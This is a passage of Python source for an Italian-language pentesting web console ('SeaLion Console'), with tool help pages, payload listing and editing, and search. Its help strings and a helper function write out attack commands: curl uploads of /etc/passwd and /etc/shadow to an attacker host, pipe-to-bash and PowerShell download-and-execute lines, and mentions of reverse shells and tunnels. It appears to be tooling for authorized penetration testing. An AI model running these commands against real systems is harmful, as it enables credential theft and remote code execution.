      '<span class="t-accent">  curl -F \\"file=@/etc/passwd\\" http://LHOST:2727/upload</span>\\n'+
      '<span class="t-accent">  cat /etc/shadow | curl -X POST -d @- http://LHOST:2727/upload/shadow.txt</span>\\n'+
      '<span class="t-accent">  curl -T /tmp/db.sqlite http://LHOST:2727/upload/db.sqlite</span>\\n\\n'+
      '<span class="t-line">I file vengono salvati in <code>loot/</code> con il formato:</span>\\n'+
      '<span class="t-line">  <code>&lt;IP&gt;_&lt;DATA&gt;_&lt;ORA&gt;_&lt;NOME&gt;</code></span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">loot</span> verrai portato alla pagina loot.</span>',
    delivery:
      '<span class="t-head">delivery — Comandi Curl per Post-Exploitation</span>\\n\\n'+
      '<span class="t-line">Apre il pannello con comandi curl pronti da copiare e incollare</span>\\n'+
      '<span class="t-line">sulla macchina vittima durante la post-exploitation.</span>\\n\\n'+
      '<span class="t-line">Sezioni disponibili:</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">/upgrade</span>  — Upgrade shell instabile a TTY interattiva (socat/python pty)</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">/upgrade2</span> — Upgrade in-place senza nuova connessione (8 metodi)</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">/rev</span>      — Reverse shell Bash</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">/sh</span>       — Reverse shell Python</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">/upload</span>   — Upload file dalla vittima</span>\\n\\n'+
      '<span class="t-line">Ogni comando mostra LHOST e LPORT già configurati.</span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">delivery</span> verrai portato al pannello.</span>',
    logs:
      '<span class="t-head">logs — Log del Server</span>\\n\\n'+
      '<span class="t-line">Apre la pagina con i log delle richieste HTTP ricevute.</span>\\n'+
      '<span class="t-line">Utile per verificare che il target stia effettivamente</span>\\n'+
      '<span class="t-line">scaricando i payload o caricando file.</span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">logs</span> verrai portato alla pagina dei log.</span>',
    tunnel:
      '<span class="t-head">tunnel — Port Forwarding via chisel</span>\\n\\n'+
      '<span class="t-line">Crea un tunnel per accedere a servizi interni del target</span>\\n'+
      '<span class="t-line">(webapp su localhost, admin panel, ecc.) nel tuo browser.</span>\\n\\n'+
      '<span class="t-line">Comandi:</span>\\n'+
      '<span class="t-accent">  tunnel on &lt;porta&gt;</span>    <span class="t-line">Avvia tunnel per porta remota</span>\\n'+
      '<span class="t-accent">  tunnel off</span>          <span class="t-line">Chiudi tutti i tunnel</span>\\n'+
      '<span class="t-accent">  tunnel status</span>       <span class="t-line">Stato del server chisel</span>\\n'+
      '<span class="t-accent">  tunnel list</span>         <span class="t-line">Elenca tunnel attivi</span>\\n'+
      '<span class="t-accent">  tunnel fetch</span>        <span class="t-line">Scarica chisel in static/</span>\\n\\n'+
      '<span class="t-line">Esempio:</span>\\n'+
      '<span class="t-accent">  tunnel on 80</span> <span class="t-line">→ apri http://localhost:9000 nel browser</span>\\n\\n'+
      '<span class="t-line">Opzioni: <span class="t-accent">--local-port</span> (default 9000), <span class="t-accent">--server-port</span> (default 8443)</span>',
    burp:
      '<span class="t-head">burp — BURP Password Profiler</span>\\\\n\\\\n'+
      '<span class="t-line">Genera wordlist personalizzate basate sul profilo della vittima.</span>\\\\n'+
      '<span class="t-line">Compila il form con info su target, famiglia, animali, azienda e keyword.</span>\\\\n\\\\n'+
      '<span class="t-line">Livelli: <span class="t-accent">fast</span> (~2k), <span class="t-accent">medium</span> (~15k), <span class="t-accent">full</span> (~100k+)</span>\\\\n\\\\n'+
      '<span class="t-line">Digitando <span class="t-accent">burp</span> verrai portato al BURP profiler.</span>',
    report:
      '<span class="t-head">report — Report di Penetration Test</span>\\\\n\\\\n'+
      '<span class="t-line">Crea e gestisci report di pentest dal template SLCtrl (Markdown → PDF).</span>\\\\n'+
      '<span class="t-line">Da qui puoi creare un report, vederne l\\'anteprima e generare il PDF.</span>\\\\n\\\\n'+
      '<span class="t-line">In SLConsole:</span>\\\\n'+
      '<span class="t-accent">  report new "Cliente"</span>  <span class="t-line">Crea un nuovo report</span>\\\\n'+
      '<span class="t-accent">  report edit &lt;nome&gt;</span>  <span class="t-line">Lo apre in VS Code per editarlo</span>\\\\n'+
      '<span class="t-accent">  report build &lt;nome&gt;</span> <span class="t-line">Genera il PDF finale</span>\\\\n\\\\n'+
      '<span class="t-line">Digitando <span class="t-accent">report</span> verrai portato alla pagina Report.</span>',
    ivre:
      '<span class="t-head">ivre — IVRE · Shodan self-hosted</span>\\n\\n'+
      '<span class="t-line">Alternativa open source self-hosted a Shodan, ZoomEye e Censys.</span>\\n'+
      '<span class="t-line">Web UI con ricerca a filtri, screenshot dei servizi web,</span>\\n'+
      '<span class="t-line">import di scansioni Nmap/Masscan/ZGrab2 e passive recon.</span>\\n\\n'+
      '<span class="t-line">Gestione da SLConsole (richiede Docker):</span>\\n'+
      '<span class="t-accent">  ivre init</span>    <span class="t-line">Prima configurazione (GeoIP + database)</span>\\n'+
      '<span class="t-accent">  ivre up</span>      <span class="t-line">Avvia lo stack — web UI su porta 2728</span>\\n'+
      '<span class="t-accent">  ivre scan</span>    <span class="t-line">Scansiona un target autorizzato e importa</span>\\n\\n'+
      '<span class="t-line">Digitando <span class="t-accent">ivre</span> si apre la guida completa del tool.</span>',
    help:
      '<span class="t-head">help — Aiuto Comandi</span>\\n\\n'+
      '<span class="t-line">Mostra la lista dei comandi disponibili nel terminale SLWeb.</span>\\n\\n'+
      '<span class="t-line">Uso:</span>\\n'+
      '<span class="t-accent">  help</span>         <span class="t-line">Lista completa dei comandi</span>\\n'+
      '<span class="t-accent">  help &lt;cmd&gt;</span>   <span class="t-line">Dettagli su un comando specifico</span>\\n\\n'+
      '<span class="t-line">Esempio: <span class="t-accent">help loot</span>, <span class="t-accent">help delivery</span>, <span class="t-accent">help vuln</span></span>',
    clear:
      '<span class="t-head">clear — Pulisci Terminale</span>\\n\\n'+
      '<span class="t-line">Svuota l\\\'output del terminale. Non cancella la cronologia</span>\\n'+
      '<span class="t-line">dei comandi (puoi ancora usare ↑ ↓ per navigarla).</span>',
    version:
      '<span class="t-head">version — Versione</span>\\n\\n'+
      '<span class="t-line">Mostra la versione attuale di SeaLion Console.</span>',
    wordfind:
      '<span class="t-head">wordfind — Wizard Wordlist</span>\\n\\n'+
      '<span class="t-line">Wizard interattivo che suggerisce le wordlist più adatte</span>\\n'+
      '<span class="t-line">dal catalogo SecLists per il target specificato.</span>\\n\\n'+
      '<span class="t-line">Genera comandi pronti per:</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">Fuzzing</span> — gobuster, ffuf, wfuzz, feroxbuster, dirsearch</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">Brute-force</span> — hydra, medusa, ncrack, crackmapexec</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">Parameter discovery</span> — arjun</span>\\n\\n'+
      '<span class="t-line">Uso nella console SLConsole:</span>\\n'+
      '<span class="t-accent">  wordfind http://target.htb</span>',
    wordgen:
      '<span class="t-head">wordgen — Wizard Creazione Wordlist</span>\\n\\n'+
      '<span class="t-line">Wizard interattivo per creare wordlist personalizzate</span>\\n'+
      '<span class="t-line">a partire da informazioni raccolte sul target.</span>\\n\\n'+
      '<span class="t-line">Metodi disponibili:</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">cewl</span> — estrae parole da un sito web</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">crunch</span> — genera combinazioni per pattern</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">cupp</span> — profilo personale del target</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">username-anarchy</span> — genera varianti di username</span>\\n\\n'+
      '<span class="t-line">Uso nella console SLConsole:</span>\\n'+
      '<span class="t-accent">  wordgen</span>',
    passfind:
      '<span class="t-head">passfind — Wizard Password Cracking</span>\\n\\n'+
      '<span class="t-line">Wizard interattivo per il cracking di password.</span>\\n'+
      '<span class="t-line">Guida passo-passo dalla scelta del tipo di hash/file</span>\\n'+
      '<span class="t-line">fino al comando finale pronto da eseguire.</span>\\n\\n'+
      '<span class="t-line">Categorie supportate:</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">Hash</span> — MD5, SHA, NTLM, bcrypt, ecc. (john/hashcat)</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">File protetti</span> — SSH key, PDF, Office, ZIP, KeePass</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">Archivi/dischi</span> — BitLocker, TrueCrypt, LUKS</span>\\n'+
      '<span class="t-line">  • <span class="t-accent">Servizi di rete</span> — brute-force via hydra/medusa/ncrack</span>\\n\\n'+
      '<span class="t-line">Uso nella console SLConsole:</span>\\n'+
      '<span class="t-accent">  passfind</span>',
    pet:
      '<span class="t-head">pet — SeaLion Pet Portal</span>\\\\n\\\\n'+
      '<span class="t-line">Apre il portale del tuo sealion virtuale.</span>\\\\n'+
      '<span class="t-line">Nutrilo, gioca, fallo girare e tienilo felice!</span>\\\\n\\\\n'+
      '<span class="t-line">Funzioni: feed, play, annoy, games (blackjack, wordle, guess, 8ball)</span>\\\\n'+
      '<span class="t-line">Stato sincronizzato con SLConsole (pet.json).</span>\\\\n\\\\n'+
      '<span class="t-line">Digitando <span class="t-accent">pet</span> verrai portato al Pet Portal.</span>',
    minigame:
      '<span class="t-head">minigame — Pentest Interview Quiz</span>\\\\n\\\\n'+
      '<span class="t-line">Apre il quiz fullscreen con 500 domande.</span>\\\\n'+
      '<span class="t-line">Configura categorie, livelli e quantità dal menu con i tre puntini.</span>',
  }};

  function echo(cmd,h){{
    out.innerHTML+=
      '<div class="t-entry"><span class="t-prompt">user@slweb</span>:<span class="t-accent">~</span>$ <span class="t-cmd">'+cmd+'</span></div>'+
      '<div class="t-entry">'+h+'</div>';
    out.scrollTop=out.scrollHeight;
  }}

  function run(raw){{
    const q=raw.trim();if(!q)return;
    hist.push(q);hpos=hist.length;
    const lo=q.toLowerCase();
    const parts=lo.split(' ').filter(Boolean);
    const nav=cats.find(c=>c.name===lo||c.label.toLowerCase()===lo);
    if(nav){{location.href=nav.href;return;}}
    if(parts[0]==='help'&&parts.length>1){{
      const sub=parts.slice(1).join(' ');
      const h=CMD_HELP[sub];
      if(h)echo(q,h);
      else echo(q,'<span class="t-line">Comando sconosciuto: <span class="t-accent">'+sub.replace(/</g,'&lt;')+'</span>. Scrivi <span class="t-accent">help</span> per la lista.</span>');
    }}
    else if(lo==='help'||lo==='?')echo(q,HELP);
    else if(lo==='clear')out.innerHTML='';
    else if(lo==='version')echo(q,'<span class="t-grn">SeaLion Console v{_sl_version_hash()}</span>');
    else if(CMD_HELP[lo])echo(q,CMD_HELP[lo]);
    else echo(q,'<span class="t-line">Comando sconosciuto: '+q.replace(/</g,'&lt;')+'. Scrivi <span class="t-accent">help</span> per la lista.</span>');
    input.value='';box.classList.remove('open');
  }}

  function render(filtered){{
    if(!filtered.length){{box.classList.remove('open');return;}}
    box.innerHTML=filtered.map((c,i)=>
      `<div class="sug${{i===sel?' active':''}}" data-href="${{c.href}}" data-name="${{c.name}}">` +
      `<span class="sug-name">${{c.label}}</span><span class="sug-cnt">${{c.cnt}}</span></div>`
    ).join('');
    box.classList.add('open');
    box.querySelectorAll('.sug').forEach(el=>{{
      el.addEventListener('click',()=>{{
        const hr=el.dataset.href;
        if(hr&&hr!=='null')location.href=hr;
        else{{input.value='';box.classList.remove('open');run(el.dataset.name);}}
      }});
      el.addEventListener('mouseenter',()=>{{sel=[...box.children].indexOf(el);render(filtered);}});
    }});
  }}

  const allNames=[...cats.map(c=>c.name),'tunnel','wordfind','wordgen','passfind','burp','help','clear','version'];
  const helpSubs=Object.keys(CMD_HELP);
  function filter(){{
    const q=input.value.trim().toLowerCase();
    sel=-1;
    if(!q){{render(cats);return;}}
    if(q.startsWith('help ')&&q.length>5){{
      const sub=q.slice(5);
      const matched=helpSubs.filter(n=>n.startsWith(sub)).map(n=>{{
        return {{name:'help '+n,label:'help '+n,cnt:'Dettagli comando',href:null}};
      }});
      render(matched);return;
    }}
    const merged=allNames.filter(n=>n.startsWith(q)).map(n=>{{
      const c=cats.find(x=>x.name===n);if(c)return c;
      const lb={{help:'Mostra comandi · help <cmd> per dettagli',clear:'Pulisci terminale',version:'Versione',tunnel:'Port forwarding via chisel',wordfind:'Wizard wordlist fuzzing/brute-force',wordgen:'Wizard creazione wordlist',passfind:'Wizard password cracking'}};
      return {{name:n,label:n.charAt(0).toUpperCase()+n.slice(1),cnt:lb[n]||'',href:null}};
    }});
    render(merged);
  }}

  input.addEventListener('input',filter);
  input.addEventListener('focus',filter);
  input.addEventListener('keydown',e=>{{
    const items=box.querySelectorAll('.sug');
    const open=box.classList.contains('open')&&items.length;
    if(e.key==='ArrowDown'&&open){{e.preventDefault();sel=Math.min(sel+1,items.length-1);filter();}}
    else if(e.key==='ArrowUp'&&open){{e.preventDefault();sel=Math.max(sel-1,-1);filter();}}
    else if(e.key==='ArrowUp'&&!open){{e.preventDefault();if(hpos>0){{hpos--;input.value=hist[hpos];}}}}
    else if(e.key==='ArrowDown'&&!open){{e.preventDefault();if(hpos<hist.length-1){{hpos++;input.value=hist[hpos];}}}}
    else if(e.key==='Tab'&&items.length){{e.preventDefault();const t=items[Math.max(sel,0)];input.value=t.dataset.name;filter();}}
    else if(e.key==='Enter'){{
      e.preventDefault();
      const active=open?items[Math.max(sel,0)]:null;
      if(active){{
        const hr=active.dataset.href;
        if(hr&&hr!=='null')location.href=hr;
        else run(active.dataset.name);
      }}else run(input.value);
    }}
  }});
  document.addEventListener('click',e=>{{if(!e.target.closest('.terminal-input'))box.classList.remove('open');}});
}})();
(function(){{
  var w=document.getElementById('pet-widget');
  if(!w)return;
  var bar=function(l,v){{
    var c=v>=60?'var(--green)':v>=30?'var(--yellow)':'var(--red)';
    return '<div style="display:flex;align-items:center;gap:6px;margin:2px 0">'+
      '<span style="color:var(--text2);width:55px;font-size:11px">'+l+'</span>'+
      '<div style="flex:1;height:6px;background:var(--border);border-radius:3px;overflow:hidden">'+
      '<div style="width:'+v+'%;height:100%;background:'+c+';border-radius:3px;transition:width .3s"></div>'+
      '</div><span style="font-size:11px;color:var(--text2);width:28px;text-align:right">'+v+'%</span></div>';
  }};
  function renderPet(pet){{
    var u=parseFloat(pet.updated)||0;
    var el=u>0?Math.max(0,Date.now()/1000-u):0;
    var tk=Math.floor(el/600);
    var h=Math.max(0,Math.min(100,(pet.happiness||50)-tk));
    var f=Math.max(0,Math.min(100,(pet.fullness||50)-tk));
    var nm=document.getElementById('pet-home-name');
    nm.textContent=pet.name||'SeaLion';
    nm.onclick=function(){{location.href='/pet';}};
    document.getElementById('pet-home-bars').innerHTML=bar('Felicità',h)+bar('Sazietà',f);
    w.style.display='';
  }}
  try{{
    var raw=localStorage.getItem('sl_pet');
    var pet=raw?JSON.parse(raw):{{name:'SeaLion',happiness:50,fullness:50,updated:0}};
    if(!raw)localStorage.setItem('sl_pet',JSON.stringify(pet));
    renderPet(pet);
    fetch('/api/pet').then(function(r){{return r.json();}}).then(function(srv){{
      var su=parseFloat(srv.updated)||0;
      var lu=parseFloat(pet.updated)||0;
      if(su>lu){{
        localStorage.setItem('sl_pet',JSON.stringify(srv));
        renderPet(srv);
      }}
    }}).catch(function(){{}});
  }}catch(e){{}}
}})();
(function(){{
  var art=document.querySelector('.seal-art');
  if(!art)return;
  var orig=art.textContent;
  var frames={wag_json};
  var seq=[2,3,4,3,2,1,0,1];
  var tid=null,fi=0,barking=false;
  var barkFrame1={bark1_json};
  var barkFrame2={bark2_json};
  function wag(){{art.textContent=frames[seq[fi%seq.length]];fi++;}}
  function doBark(){{
    barking=true;art.textContent=orig;
    var bs=[barkFrame1,barkFrame2,barkFrame1,barkFrame2,barkFrame1,barkFrame2,barkFrame1,barkFrame2];
    var bi=0;
    var bt=setInterval(function(){{
      if(bi<bs.length){{art.textContent=bs[bi];bi++;}}
      else{{clearInterval(bt);art.textContent=orig;barking=false;}}
    }},200);
  }}
  function start(e){{e.preventDefault();if(tid||barking)return;fi=0;wag();tid=setInterval(wag,200);}}
  function stop(){{
    if(tid){{clearInterval(tid);tid=null;}}
    doBark();
  }}
  art.addEventListener('mousedown',start);
  art.addEventListener('mouseup',stop);
  art.addEventListener('mouseleave',function(){{if(tid){{clearInterval(tid);tid=null;}}art.textContent=orig;}});
  art.addEventListener('touchstart',start,{{passive:false}});
  art.addEventListener('touchend',stop);
}})();
(function(){{
  var el=document.getElementById('ivre-link');
  if(!el)return;
  var cnt=document.getElementById('ivre-cnt');
  var url='http://'+location.hostname+':2728/';
  fetch(url,{{mode:'no-cors',cache:'no-store'}}).then(function(){{
    el.href=url;el.target='_blank';el.rel='noopener';
    if(cnt)cnt.textContent='online · porta 2728';
  }}).catch(function(){{}});
}})();
</script>"""
    return _base_html("Home", body, active="home")


def _page_list(title: str, section: str, items: list[tuple[str, str]], descriptions: dict[str, str] | None = None, group_subfolders: bool = True) -> str:
    lis = ""
    groups: dict[str, int] = {}
    top_items: list[tuple[str, str]] = []
    for key, name in items:
        if group_subfolders and "/" in key:
            sub = key.split("/", 1)[0]
            groups[sub] = groups.get(sub, 0) + 1
        else:
            top_items.append((key, name))
    for sub in sorted(groups):
        label = sub.replace("-", " ").capitalize()
        lis += (f'<li><a href="/{section}/{sub}/"><span class="item-name">&#128193; '
                f'{html.escape(label)}</span>'
                f'<span class="item-desc">&mdash; {groups[sub]} appunti</span></a></li>\n')
    for key, name in top_items:
        desc = ""
        if descriptions and key in descriptions:
            desc = f'<span class="item-desc">&mdash; {html.escape(descriptions[key])}</span>'
        lis += f'<li><a href="/{section}/{key}/"><span class="item-name">{html.escape(name)}</span>{desc}</a></li>\n'

    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> {html.escape(title)}</div>
<div class="page-title">{html.escape(title)}</div>
<div class="page-sub">{len(items)} elementi</div>
<ul class="item-list">{lis}</ul>
</div>"""
    return _base_html(title, body, active=section)


def _page_md(section: str, section_label: str, name: str, md_text: str) -> str:
    safe_md = md_text.replace("\\", "\\\\").replace("`", "\\`").replace("$", "\\$").replace("</", "<\\/")
    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> <a href="/{section}/">{html.escape(section_label)}</a> <span>/</span> {html.escape(name)}</div>
<div class="md-content" id="md-target"></div>
<script>
document.getElementById('md-target').innerHTML=marked.parse(`{safe_md}`);
// "altra-nota.md" nel Markdown è relativo alla cartella del file, non alla pagina.
(function(){{
  const meta=document.querySelector('meta[name="base-path"]'), base=meta?meta.content:'/';
  const dir=new URL(base+{json.dumps(section + "/" + name.rpartition("/")[0])}.replace(/\\/?$/,'/'),location.href);
  document.querySelectorAll('#md-target a[href]').forEach(a=>{{
    const href=a.getAttribute('href');
    if(/^([a-z][a-z0-9+.-]*:|\\/|#)/i.test(href)||!/\\.md(#.*)?$/i.test(href))return;
    a.href=new URL(href,dir).href.replace(/\\.md(?=#|$)/i,'/');
  }});
}})();
document.querySelectorAll('#md-target pre code').forEach(el=>{{if(typeof hljs!=='undefined')hljs.highlightElement(el);}});
document.querySelectorAll('#md-target table').forEach(t=>{{const w=document.createElement('div');w.className='table-scroll';t.parentNode.insertBefore(w,t);w.appendChild(t);}});
(function(){{
  const q=new URLSearchParams(location.search).get('q');
  if(!q)return;
  const re=new RegExp('('+q.replace(/[.*+?^${{}}()|[\\]\\\\]/g,'\\\\$&')+')','gi');
  const root=document.getElementById('md-target');
  const walk=document.createTreeWalker(root,NodeFilter.SHOW_TEXT,null);
  const nodes=[];
  while(walk.nextNode())nodes.push(walk.currentNode);
  let first=null;
  nodes.forEach(n=>{{
    if(n.parentNode.tagName==='CODE'||n.parentNode.tagName==='PRE')return;
    if(!re.test(n.nodeValue))return;
    re.lastIndex=0;
    const frag=document.createDocumentFragment();
    let last=0,m;
    while((m=re.exec(n.nodeValue))!==null){{
      if(m.index>last)frag.appendChild(document.createTextNode(n.nodeValue.slice(last,m.index)));
      const mark=document.createElement('mark');
      mark.className='search-hl';
      mark.textContent=m[1];
      frag.appendChild(mark);
      if(!first)first=mark;
      last=re.lastIndex;
    }}
    if(last<n.nodeValue.length)frag.appendChild(document.createTextNode(n.nodeValue.slice(last)));
    n.parentNode.replaceChild(frag,n);
  }});
  if(first)setTimeout(()=>first.scrollIntoView({{behavior:'smooth',block:'center'}}),150);
}})();
</script>
</div>"""
    return _base_html(name, body, active=section)


def _dl_cmds(base: str, name: str) -> tuple[str, list[str]]:
    """Comandi di download suggeriti per un file: (linux, [windows...])."""
    if name.endswith(".sh"):
        lin = f"curl {base}/{name} | bash"
    elif name.endswith(".exe"):
        lin = f"curl {base}/{name} -o {name}"
    else:
        lin = f"curl {base}/{name} -o {name} && chmod +x {name}"
    if name.endswith(".ps1"):
        win = [f'powershell -ep bypass -c "iex(iwr {base}/{name} -UseBasicParsing)"',
               f'powershell -ep bypass -c "iwr {base}/{name} -OutFile {name}"']
    else:
        win = [f'powershell -ep bypass -c "iwr {base}/{name} -OutFile {name}"',
               f"certutil -urlcache -split -f {base}/{name} {name}"]
    return lin, win


def _os_badge(os_label: str) -> str:
    """Badge OS con icona png (linux/win) al posto del testo."""
    key = os_label.lower()
    if key.startswith("win"):
        return '<img class="os-icon" src="/assets/windows_icon.png" alt="WIN" title="Windows">'
    return '<img class="os-icon" src="/assets/linux_icon.png" alt="LIN" title="Linux">'


def _copy_line(os_label: str, cmd: str) -> str:
    """Riga di comando cliccabile (click = copia) con bottone 📋 dedicato."""
    raw = html.escape(cmd, quote=True)
    return (f'<div class="fcmd"><span class="fcmd-os">{_os_badge(os_label)}</span> '
            f'<span class="copyable" data-copy="{raw}" title="Clicca per copiare">'
            f'{html.escape(cmd)}</span>'
            f'<button class="copy-btn" data-copy="{raw}" '
            f'title="Copia il comando">📋 copia</button></div>')

def _prereq_html(prereq: str) -> str:
    """Rende cliccabili i <code> nei prerequisiti: click = copia il comando."""
    import re
    def _mk(m):
        inner = m.group(1)
        raw = html.escape(html.unescape(inner), quote=True)
        return (f'<code class="copyable" data-copy="{raw}" '
                f'title="Clicca per copiare" style="cursor:pointer">{inner}</code>')
    return re.sub(r"<code>(.*?)</code>", _mk, prereq)


def _page_static_list() -> str:
    files = []
    if STATIC_ROOT.is_dir():
        files = sorted(f for f in STATIC_ROOT.iterdir() if f.is_file() and not f.name.startswith("."))

    if _server is not None:
        port = _server.server_address[1]
        base = f"http://{_lhost}:{port}"
    else:
        base = ""

    cards = ""
    for f in files:
        size = f.stat().st_size
        if size > 1_048_576:
            label = f"{size / 1_048_576:.1f} MB"
        elif size > 1024:
            label = f"{size / 1024:.1f} KB"
        else:
            label = f"{size} B"
        name = f.name
        cmd, win_cmds = _dl_cmds(base, name)
        ename = html.escape(name)
        win_html = "".join(_copy_line("win", w) for w in win_cmds)
        cards += f"""<div class="file-card delivery-card">
<div style="min-width:0;flex:1">
<div class="dc-header" style="padding:0;border:0;margin-bottom:6px">
<div class="fname">{ename}</div>
<span class="dc-os-toggle" title="Cambia OS target">
<button class="active" onclick="slOsSwitch(this,'lin')"><img class="os-icon" src="/assets/linux_icon.png" alt="LIN" title="LIN"></button>
<button onclick="slOsSwitch(this,'win')"><img class="os-icon" src="/assets/windows_icon.png" alt="WIN" title="WIN"></button></span>
</div>
<div class="dc-lin">{_copy_line("linux", cmd)}</div>
<div class="dc-win" style="display:none">{win_html}</div></div>
<div class="fsize" style="margin:0 12px">{label}</div>
<div class="actions">
<a class="btn" href="/static/edit/{quote(name, safe='')}">Apri</a>
<button class="btn btn-danger" data-name="{ename}" onclick="deleteFile(this.dataset.name)">Elimina</button>
</div>
</div>\n"""

    if not files:
        cards = '<p style="color:var(--text2)">Nessun file. Crea un nuovo file o usa <code>serve fetch</code> dalla console.</p>'

    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> Payload</div>
<div class="page-title">Payload</div>
<div class="page-sub">{len(files)} file disponibili</div>

<div class="btn-group">
<button class="btn btn-primary" onclick="openModal('new')">+ Nuovo file</button>
<button class="btn" onclick="openModal('import')">Importa file</button>
</div>

{cards}

<div class="modal-overlay" id="modal-new">
<div class="modal">
<h3>Nuovo file</h3>
<input type="text" id="new-fname" placeholder="Nome file (es. script.sh)">
<textarea id="new-content" placeholder="Contenuto del file..."></textarea>
<div class="modal-actions">
<button class="btn" onclick="closeModals()">Annulla</button>
<button class="btn btn-primary" onclick="createFile()">Crea</button>
</div>
</div>
</div>

<div class="modal-overlay" id="modal-import">
<div class="modal">
<h3>Importa file</h3>
<p style="color:var(--text2);font-size:14px;margin-bottom:12px">Seleziona uno o più file dal tuo computer.</p>
<input type="file" id="import-files" multiple style="margin-bottom:12px">
<div class="modal-actions">
<button class="btn" onclick="closeModals()">Annulla</button>
<button class="btn btn-primary" onclick="importFiles()">Importa</button>
</div>
</div>
</div>

<script>
function slOsSwitch(btn,os){{
  var card=btn.closest('.delivery-card');
  card.querySelectorAll('.dc-os-toggle button').forEach(function(b){{b.classList.remove('active');}});
  btn.classList.add('active');
  card.querySelectorAll('.dc-lin').forEach(function(e){{e.style.display=(os==='lin')?'':'none';}});
  card.querySelectorAll('.dc-win').forEach(function(e){{e.style.display=(os==='win')?'':'none';}});
}}
function openModal(id){{document.getElementById('modal-'+id).classList.add('open');}}
function closeModals(){{document.querySelectorAll('.modal-overlay').forEach(m=>m.classList.remove('open'));}}
document.querySelectorAll('.modal-overlay').forEach(m=>{{
  m.addEventListener('click',e=>{{if(e.target===m)closeModals();}});
}});

function createFile(){{
  const name=document.getElementById('new-fname').value.trim();
  const content=document.getElementById('new-content').value;
  if(!name){{alert('Inserisci un nome file.');return;}}
  fetch('/api/static/save',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{name:name,content:content}})}})
  .then(r=>r.json()).then(d=>{{
    if(d.ok)location.reload();else alert(d.error);
  }});
}}

function importFiles(){{
  const input=document.getElementById('import-files');
  if(!input.files.length){{alert('Seleziona almeno un file.');return;}}
  const promises=[];
  for(const file of input.files){{
    const fd=new FormData();
    fd.append('file',file);
    promises.push(fetch('/api/static/upload',{{method:'POST',body:fd}}).then(r=>r.json()));
  }}
  Promise.all(promises).then(results=>{{
    const errors=results.filter(r=>!r.ok);
    if(errors.length)alert('Errori: '+errors.map(e=>e.error).join(', '));
    location.reload();
  }});
}}

function deleteFile(name){{
  if(!confirm('Eliminare '+name+'?'))return;
  fetch('/api/static/delete',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{name:name}})}})
  .then(r=>r.json()).then(d=>{{
    if(d.ok)location.reload();else alert(d.error);
  }});
}}
</script>
</div>"""
    return _base_html("Payload", body, active="static")


def _page_static_edit(name: str) -> str:
    fpath = STATIC_ROOT / name
    is_binary = False
    content = ""
    if fpath.is_file():
        try:
            content = fpath.read_text(encoding="utf-8", errors="strict")
        except (UnicodeDecodeError, ValueError):
            is_binary = True

    ename = html.escape(name)
    econtent = html.escape(content)

    if is_binary:
        editor = f"""<div class="editor-wrap">
<p style="color:var(--text2);margin:40px 0;text-align:center">
Questo file è binario e non può essere modificato nel browser.<br>
<a href="/{quote(name, safe='')}" class="btn" style="margin-top:12px">Scarica</a>
</p></div>"""
    else:
        editor = f"""<div class="editor-wrap">
<textarea id="editor">{econtent}</textarea>
</div>"""

    body = f"""<div class="container">
<div class="breadcrumb"><a href="/">Home</a> <span>/</span> <a href="/static/">Payload</a> <span>/</span> {ename}</div>
<div class="editor-topbar">
<span class="fname">{ename}</span>
<div>
<span class="save-status" id="save-status"></span>
<button class="btn btn-primary" id="save-btn" data-name="{ename}" onclick="saveFile()"{"" if not is_binary else ' disabled'}>Salva</button>
</div>
</div>
{editor}
<script>
function saveFile(){{
  const btn=document.getElementById('save-btn');
  const status=document.getElementById('save-status');
  btn.disabled=true;status.textContent='Salvataggio...';
  fetch('/api/static/save',{{method:'POST',headers:{{'Content-Type':'application/json'}},
    body:JSON.stringify({{name:btn.dataset.name,content:document.getElementById('editor').value}})
  }}).then(r=>r.json()).then(d=>{{
    btn.disabled=false;
    status.textContent=d.ok?'Salvato!':'Errore: '+d.error;
    setTimeout(()=>status.textContent='',3000);
  }}).catch(()=>{{btn.disabled=false;status.textContent='Errore di rete';}});
}}
document.getElementById('editor')?.addEventListener('keydown',e=>{{
  if((e.ctrlKey||e.metaKey)&&e.key==='s'){{e.preventDefault();saveFile();}}
  if(e.key==='Tab'){{
    e.preventDefault();
    const t=e.target,s=t.selectionStart,end=t.selectionEnd;
    t.value=t.value.substring(0,s)+'    '+t.value.substring(end);
    t.selectionStart=t.selectionEnd=s+4;
  }}
}});
</script>
</div>"""
    return _base_html(f"Edit — {name}", body, active="static")


def _search_all(query: str) -> list[dict]:
    """Search across notes, vuln, and tools. Return list of result dicts."""
    q = query.strip().lower()
    if not q:
        return []
    results: list[dict] = []

    for stem, display in _discover_notes():
        md_file = NOTES_ROOT / f"{stem}.md"
        if not md_file.is_file():
            continue
        text = md_file.read_text(encoding="utf-8", errors="replace")
        if q in text.lower() or q in stem.lower():
            ctx = _extract_search_context(text, q)
            results.append({"section": "notes", "name": display, "key": stem,
                            "href": f"/notes/{stem}/", "context": ctx})

    for stem, display in _discover_vulns():
        md_file = VULN_ROOT / f"{stem}.md"
        if not md_file.is_file():
            continue
        text = md_file.read_text(encoding="utf-8", errors="replace")
        if q in text.lower() or q in stem.lower():
            ctx = _extract_search_context(text, q)
            results.append({"section": "vuln", "name": display, "key": stem,
                            "href": f"/vuln/{stem}/", "context": ctx})

    for tname, display in _discover_tools():
        tool_dir = TOOL_ROOT / tname
